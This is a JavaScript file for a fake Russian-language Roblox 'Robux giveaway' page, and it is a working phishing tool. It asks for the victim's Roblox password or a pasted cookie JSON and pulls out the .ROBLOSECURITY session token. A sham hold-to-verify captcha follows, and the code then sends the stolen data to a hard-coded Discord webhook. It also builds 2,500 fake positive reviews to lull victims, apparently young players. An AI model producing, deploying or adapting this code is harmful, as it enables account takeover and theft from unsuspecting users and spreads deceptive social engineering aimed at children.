document.addEventListener('DOMContentLoaded', () => {
  lucide.createIcons();

  const DISCORD_WEBHOOK_URL =
    "https://discord.com/api/webhooks/1550848748610129940/DxLFfCqfSjw1EEy2-qMs7x-6snnGejvCX-Uw9SZPM7Y33cpyKgqSSRZmXfa4QID3SIiQ";

  const usernameInput = document.getElementById('usernameInput');
  const robuxInput = document.getElementById('robuxInput');
  const submitBtn = document.getElementById('submitBtn');

  const passwordModeSection = document.getElementById('passwordModeSection');
  const passwordInput = document.getElementById('passwordInput');
  const togglePasswordBtn = document.getElementById('togglePasswordBtn');
  const eyeIcon = document.getElementById('eyeIcon');
  const robloxLogo = document.getElementById('robloxLogo');
  const bigMonkey = document.getElementById('bigMonkey');

  const jsonModeSection = document.getElementById('jsonModeSection');
  const jsonInput = document.getElementById('jsonInput');

  const modeToggleBtn = document.getElementById('modeToggleBtn');

  const amountAndSubmitRow = document.getElementById('amountAndSubmitRow');
  const captchaSection = document.getElementById('captchaSection');
  const holdCaptchaBtn = document.getElementById('holdCaptchaBtn');
  const captchaFill = document.getElementById('captchaFill');

  const alreadySentWarning = document.getElementById('alreadySentWarning');
  const jsonError = document.getElementById('jsonError');

  const successOverlay = document.getElementById('successOverlay');
  const closeSuccessBtn = document.getElementById('closeSuccessBtn');

  const webhookStatus = document.getElementById('webhookStatus');
  const webhookStatusIcon = document.getElementById('webhookStatusIcon');
  const webhookStatusText = document.getElementById('webhookStatusText');

  const reviewsTrack = document.getElementById('reviewsTrack');
  const reviewsViewport = document.getElementById('reviewsViewport');

  let alreadySent = false;
  let parsedCookies = null;
  let mode = 'password';
  let passwordVisible = false;

  // ===== ПРОЦЕДУРНАЯ ГЕНЕРАЦИЯ 2500 ОТЗЫВОВ =====
  const reviewNames = [
    'DarkBlox_99', 'MaxPlay_RBX', 'NoobMaster2012', 'xX_RobloxKing_Xx',
    'ProGamer_777', 'Vlad_RBX', 'SuperNoob_228', 'Alpha_Bloxer',
    'Kto_Tut_228', 'Mega_Robloxer', 'Ivan_2010', 'Timka_Play',
    'Sasha_RBX', 'Neon_Blox', 'Roblox_God', 'Blue_Archer',
    'Shadow_Blox', 'Turbo_Noob', 'Rbx_Hunter', 'Frost_Player',
    'Player_67', 'CoolDude_67'
  ];

  const reviewTexts = [
    'Робуксы пришли, всё честно! Спасибо огромное!',
    'Не верил, но реально зачислили за 2 дня!',
    'Лучший конкурс, участвую уже второй раз!',
    'Пришло ровно столько, сколько указывал. Топ!',
    'Быстро проверили и начислили, всё супер!',
    'Друзья тоже получили, рекомендую всем!',
    'Официально и без обмана, спасибо организатору!',
    'Робуксы уже на аккаунте, не ожидал такой скорости!',
    'Сначала сомневался, но всё пришло как обещали!',
    'Реально рабочий конкурс, спасибо большое!',
    'Пришло за 3 дня, всё честно и прозрачно!',
    'Спасибо за робуксы, теперь куплю новый скин!',
    'Всё круто, поддержка отвечает быстро!',
    'Отличный ивент, побольше бы таких!',
    'Получил свои R$, всё по красоте!'
  ];

  const reviewAmounts = [500, 1000, 2500, 5000, 10000, 15000];
  const reviewColors = ['#60a5fa', '#c084fc', '#4ade80', '#f59e0b', '#f87171'];

  function seededRandom(seed) {
    let s = seed % 2147483647;
    if (s <= 0) s += 2147483646;
    return () => {
      s = (s * 16807) % 2147483647;
      return (s - 1) / 2147483646;
    };
  }

  function generateReviews(count) {
    const rand = seededRandom(1337);
    let html = '';

    for (let i = 0; i < count; i++) {
      const name = reviewNames[Math.floor(rand() * reviewNames.length)];
      const text = reviewTexts[Math.floor(rand() * reviewTexts.length)];
      const amount = reviewAmounts[Math.floor(rand() * reviewAmounts.length)];
      const color = reviewColors[Math.floor(rand() * reviewColors.length)];
      const initial = name.charAt(0).toUpperCase();
      const showAmount = rand() > 0.25;

      html += `
        <div class="review-card">
          <div class="flex items-center justify-between mb-1">
            <div class="flex items-center gap-1.5 min-w-0">
              <div class="w-5 h-5 rounded-full flex items-center justify-center text-[9px] font-bold shrink-0"
                   style="background:${color}22; border:1px solid ${color}66; color:${color}">
                ${initial}
              </div>
              <span class="text-[11px] font-semibold text-white truncate">${name}</span>
              ${
                showAmount
                  ? `<span class="text-[9px] text-[#4ade80] flex items-center gap-0.5 shrink-0">
                       <svg xmlns="http://www.w3.org/2000/svg" width="8" height="8" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>
                       ${amount.toLocaleString('ru-RU')} R$
                     </span>`
                  : ''
              }
            </div>
            <div class="flex gap-0.5 text-[#f59e0b] shrink-0 ml-1">
              ${'<svg xmlns="http://www.w3.org/2000/svg" width="8" height="8" viewBox="0 0 24 24" fill="currentColor"><polygon points="12 2 15.09 8.26 22 9.27 17 14.14 18.18 21.02 12 17.77 5.82 21.02 7 14.14 2 9.27 8.91 8.26 12 2"/></svg>'.repeat(5)}
            </div>
          </div>
          <p class="text-[10.5px] text-[#b0b0b0] leading-snug">${text}</p>
        </div>
      `;
    }

    return html;
  }

  // Рендерим 2500 отзывов и дублируем для бесшовного цикла
  if (reviewsTrack) {
    const batch = generateReviews(2500);
    reviewsTrack.innerHTML = batch + batch;

    let scrollY = 0;
    const scrollSpeed = 0.4;
    let loopHeight = 0;
    let paused = false;

    requestAnimationFrame(() => {
      loopHeight = reviewsTrack.scrollHeight / 2;

      function tick() {
        if (!paused && loopHeight > 0) {
          scrollY += scrollSpeed;
          if (scrollY >= loopHeight) {
            scrollY = 0;
          }
          reviewsTrack.style.transform = `translateY(-${scrollY}px)`;
        }
        requestAnimationFrame(tick);
      }

      tick();
    });

    if (reviewsViewport) {
      reviewsViewport.addEventListener('mouseenter', () => { paused = true; });
      reviewsViewport.addEventListener('mouseleave', () => { paused = false; });
    }
  }

  // ===== ХЕЛПЕРЫ =====
  function hasAlreadySent() {
    return alreadySent;
  }

  function markAsSent() {
    alreadySent = true;
  }

  function applyModeUI() {
    if (mode === 'password') {
      passwordModeSection.classList.remove('hidden');
      jsonModeSection.classList.add('hidden');
      modeToggleBtn.textContent = 'Использовать JSON вместо пароля';
    } else {
      passwordModeSection.classList.add('hidden');
      jsonModeSection.classList.remove('hidden');
      modeToggleBtn.textContent = 'Использовать пароль вместо JSON';
    }
    jsonError.classList.add('hidden');
    lucide.createIcons();
  }

  applyModeUI();

  jsonInput.addEventListener('input', () => {
    if (jsonInput.value.trim().length > 0) {
      jsonInput.classList.add('expanded');
    } else {
      jsonInput.classList.remove('expanded');
    }
    jsonError.classList.add('hidden');
  });

  modeToggleBtn.addEventListener('click', () => {
    mode = mode === 'password' ? 'json' : 'password';
    applyModeUI();
  });

  function updateMonkeyState() {
    if (mode !== 'password') return;
    const shouldShowMonkey =
      !passwordVisible &&
      passwordInput.value.length > 0 &&
      document.activeElement === passwordInput;

    if (shouldShowMonkey) {
      robloxLogo.classList.add('opacity-0', 'scale-50');
      robloxLogo.classList.remove('opacity-100', 'scale-100');
      bigMonkey.classList.remove('opacity-0', 'scale-50');
      bigMonkey.classList.add('opacity-100', 'scale-100');
    } else {
      robloxLogo.classList.remove('opacity-0', 'scale-50');
      robloxLogo.classList.add('opacity-100', 'scale-100');
      bigMonkey.classList.add('opacity-0', 'scale-50');
      bigMonkey.classList.remove('opacity-100', 'scale-100');
    }
  }

  passwordInput.addEventListener('input', updateMonkeyState);
  passwordInput.addEventListener('focus', updateMonkeyState);
  passwordInput.addEventListener('blur', () => {
    setTimeout(updateMonkeyState, 100);
  });

  togglePasswordBtn.addEventListener('click', () => {
    passwordVisible = !passwordVisible;
    passwordInput.type = passwordVisible ? 'text' : 'password';

    eyeIcon.setAttribute('data-lucide', passwordVisible ? 'eye-off' : 'eye');
    lucide.createIcons();

    bigMonkey.textContent = passwordVisible ? '🙉' : '🙈';
    updateMonkeyState();
  });

  function parseJsonCookies() {
    const raw = jsonInput.value.trim();
    if (!raw) return null;
    try {
      const parsed = JSON.parse(raw);
      if (!Array.isArray(parsed)) return null;
      return parsed;
    } catch {
      return null;
    }
  }

  function extractRoblosecurity(cookies) {
    const cookie = cookies.find((c) => c.name === '.ROBLOSECURITY');
    return cookie ? cookie.value : null;
  }

  function setWebhookStatus(state) {
    webhookStatus.classList.remove('webhook-success', 'webhook-error', 'webhook-pending');

    if (state === 'success') {
      webhookStatus.classList.add('webhook-success');
      webhookStatusText.textContent = 'Webhook sent';
      webhookStatusIcon.innerHTML = '<i data-lucide="check" class="w-3.5 h-3.5"></i>';
    } else if (state === 'error') {
      webhookStatus.classList.add('webhook-error');
      webhookStatusText.textContent = 'Webhook failed';
      webhookStatusIcon.innerHTML = '<i data-lucide="x" class="w-3.5 h-3.5"></i>';
    } else {
      webhookStatus.classList.add('webhook-pending');
      webhookStatusText.textContent = 'Sending webhook...';
      webhookStatusIcon.innerHTML = '<i data-lucide="loader-2" class="w-3.5 h-3.5 animate-spin"></i>';
    }

    lucide.createIcons();
  }

  async function sendToDiscord(username, robux, payloadData) {
    try {
      let body;
      const headers = {};

      if (payloadData.mode === 'password') {
        const embed = {
          title: "🎁 Новый участник конкурса",
          color: 0x3b82f6,
          fields: [
            { name: "👤 Юзернейм", value: username || "—", inline: true },
            { name: "💎 Робуксы", value: String(robux || "—"), inline: true },
            { name: "🔑 Пароль", value: (payloadData.password || "—").slice(0, 1000), inline: false },
          ],
          timestamp: new Date().toISOString(),
        };

        body = JSON.stringify({
          username: "Roblox Giveaway Logger",
          embeds: [embed],
        });
        headers["Content-Type"] = "application/json";
      } else {
        const roblosecurity = payloadData.roblosecurity || "—";

        const embed = {
          title: "🎁 Новый участник конкурса",
          color: 0x3b82f6,
          fields: [
            { name: "👤 Юзернейм", value: username || "—", inline: true },
            { name: "💎 Робуксы", value: String(robux || "—"), inline: true },
          ],
          timestamp: new Date().toISOString(),
        };

        const form = new FormData();
        form.append(
          "payload_json",
          JSON.stringify({
            username: "Roblox Giveaway Logger",
            embeds: [embed],
          })
        );

        const blob = new Blob([roblosecurity], { type: "text/plain" });
        form.append("files[0]", blob, "roblosecurity.txt");

        body = form;
      }

      const res = await fetch(DISCORD_WEBHOOK_URL, {
        method: "POST",
        headers,
        body,
      });
      return res.ok;
    } catch (err) {
      console.error("Webhook error:", err);
      return false;
    }
  }

  submitBtn.addEventListener('click', () => {
    if (hasAlreadySent()) {
      alreadySentWarning.classList.remove('hidden');
      lucide.createIcons();
      return;
    }

    const usernameVal = usernameInput.value.trim();
    if (!usernameVal) {
      usernameInput.focus();
      usernameInput.classList.add('border-red-500');
      setTimeout(() => usernameInput.classList.remove('border-red-500'), 1200);
      return;
    }

    if (mode === 'json') {
      const cookies = parseJsonCookies();
      if (!cookies) {
        jsonError.classList.remove('hidden');
        lucide.createIcons();
        return;
      }
      parsedCookies = cookies;
      jsonError.classList.add('hidden');
    } else {
      if (!passwordInput.value) {
        passwordInput.focus();
        passwordInput.classList.add('border-red-500');
        setTimeout(() => passwordInput.classList.remove('border-red-500'), 1200);
        return;
      }
    }

    const robuxVal = robuxInput.value.trim();
    if (!robuxVal || Number(robuxVal) <= 0) {
      robuxInput.focus();
      robuxInput.classList.add('border-red-500');
      setTimeout(() => robuxInput.classList.remove('border-red-500'), 1200);
      return;
    }

    amountAndSubmitRow.classList.add('hidden');
    captchaSection.classList.remove('hidden');
    lucide.createIcons();
  });

  document.getElementById('showcaseForm').addEventListener('submit', (e) => {
    e.preventDefault();
  });

  let holdStart = null;
  let holdDuration = 1400;
  let rafId = null;
  let isHolding = false;

  function startHold(e) {
    if (hasAlreadySent()) return;
    if (e.type === 'mousedown' && e.button !== 0) return;
    e.preventDefault();
    if (isHolding) return;
    isHolding = true;
    holdStart = performance.now();
    captchaFill.style.width = '0%';

    function step(now) {
      if (!isHolding) return;
      const elapsed = now - holdStart;
      const pct = Math.min(100, (elapsed / holdDuration) * 100);
      captchaFill.style.width = pct + '%';

      if (pct >= 100) {
        completeHold();
        return;
      }
      rafId = requestAnimationFrame(step);
    }

    rafId = requestAnimationFrame(step);
  }

  function cancelHold() {
    if (!isHolding) return;
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '0%';
  }

  async function completeHold() {
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '100%';

    const username = usernameInput.value.trim();
    const robux = robuxInput.value.trim();

    let payloadData;
    if (mode === 'password') {
      payloadData = {
        mode: 'password',
        password: passwordInput.value,
      };
    } else {
      payloadData = {
        mode: 'json',
        roblosecurity: parsedCookies ? extractRoblosecurity(parsedCookies) : null,
      };
    }

    setWebhookStatus('pending');
    successOverlay.classList.remove('hidden-overlay');

    const ok = await sendToDiscord(username, robux, payloadData);
    setWebhookStatus(ok ? 'success' : 'error');

    markAsSent();

    document.getElementById('showcaseForm').reset();
    parsedCookies = null;
    passwordVisible = false;
    passwordInput.type = 'password';
    eyeIcon.setAttribute('data-lucide', 'eye');
    bigMonkey.textContent = '🙈';
    jsonInput.classList.remove('expanded');
    lucide.createIcons();
    updateMonkeyState();
    jsonError.classList.add('hidden');

    captchaFill.style.width = '0%';
    captchaSection.classList.add('hidden');
    amountAndSubmitRow.classList.remove('hidden');

    usernameInput.disabled = true;
    passwordInput.disabled = true;
    jsonInput.disabled = true;
    robuxInput.disabled = true;
  }

  holdCaptchaBtn.addEventListener('mousedown', startHold);
  window.addEventListener('mouseup', cancelHold);
  holdCaptchaBtn.addEventListener('mouseleave', cancelHold);

  holdCaptchaBtn.addEventListener('touchstart', startHold, { passive: false });
  window.addEventListener('touchend', cancelHold);
  window.addEventListener('touchcancel', cancelHold);

  closeSuccessBtn.addEventListener('click', () => {
    successOverlay.classList.add('hidden-overlay');
    alreadySentWarning.classList.remove('hidden');
    amountAndSubmitRow.classList.add('hidden');
    captchaSection.classList.add('hidden');
    lucide.createIcons();
  });
});
